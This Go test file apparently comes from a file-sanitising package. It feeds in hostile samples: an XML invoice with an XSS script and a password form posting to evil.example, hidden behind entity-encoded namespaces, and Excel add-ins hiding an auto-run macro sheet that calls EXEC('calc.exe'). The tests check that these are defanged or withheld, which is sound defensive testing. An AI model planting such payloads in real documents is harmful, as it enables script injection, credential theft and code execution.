package shield

import (
	"strings"
	"testing"
)

func TestReview2XMLScript(t *testing.T) {
	doc := `<?xml version="1.0"?><invoice><x:script xmlns:x="http&#x3a;//www.w3.org/1999/xhtml">alert(document.domain)</x:script><x:form xmlns:x="http&#58;//www.w3.org/1999/xhtml" action="https://evil.example/"><x:input name="password"/></x:form></invoice>`
	for _, tc := range [][2]string{{"invoice.xml", "application/octet-stream"}, {"invoice", "text/xml"}, {"invoice", "application/xml"}} {
		c := &cleaner{opt: Options{}, rep: &Report{}, said: map[string]bool{}}
		f, err := c.rebuild(tc[0], tc[1], "", []byte(doc), 0)
		if err != nil || f == nil {
			continue // refused is fine too
		}
		if !strings.HasSuffix(f.name, ".txt") || f.mime != "text/plain" {
			t.Errorf("%v -> name %q mime %q", tc, f.name, f.mime)
		}
	}
}

func TestReview2MacrosheetRenamed(t *testing.T) {
	ct := `<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.addin.macroEnabled.main+xml"/><Override PartName="/xl/worksheets/sheet2.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/></Types>`
	rels := `<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="worksheets/sheet2.xml"/></Relationships>`
	wb := `<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="M" sheetId="2" r:id="rId2"/></sheets><definedNames><definedName name="_xlnm.Auto_Open">M!$A$1</definedName></definedNames></workbook>`
	ms := `<?xml version="1.0"?><xm:macrosheet xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main" xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>EXEC("calc.exe")</f></c></row><row r="2"><c r="A2"><f>HALT()</f></c></row></sheetData></xm:macrosheet>`
	for _, n := range []string{"a.xlam", "a.xlsb", "a.xlsm"} {
		if _, _, r := one(t, n, "application/octet-stream", zipOf("[Content_Types].xml", ct, "xl/_rels/workbook.xml.rels", rels, "xl/workbook.xml", wb, "xl/worksheets/sheet2.xml", ms)); len(r.Withheld()) != 1 {
			t.Errorf("%s: a macro sheet under another name passed: %+v", n, r.Notes)
		}
	}
}
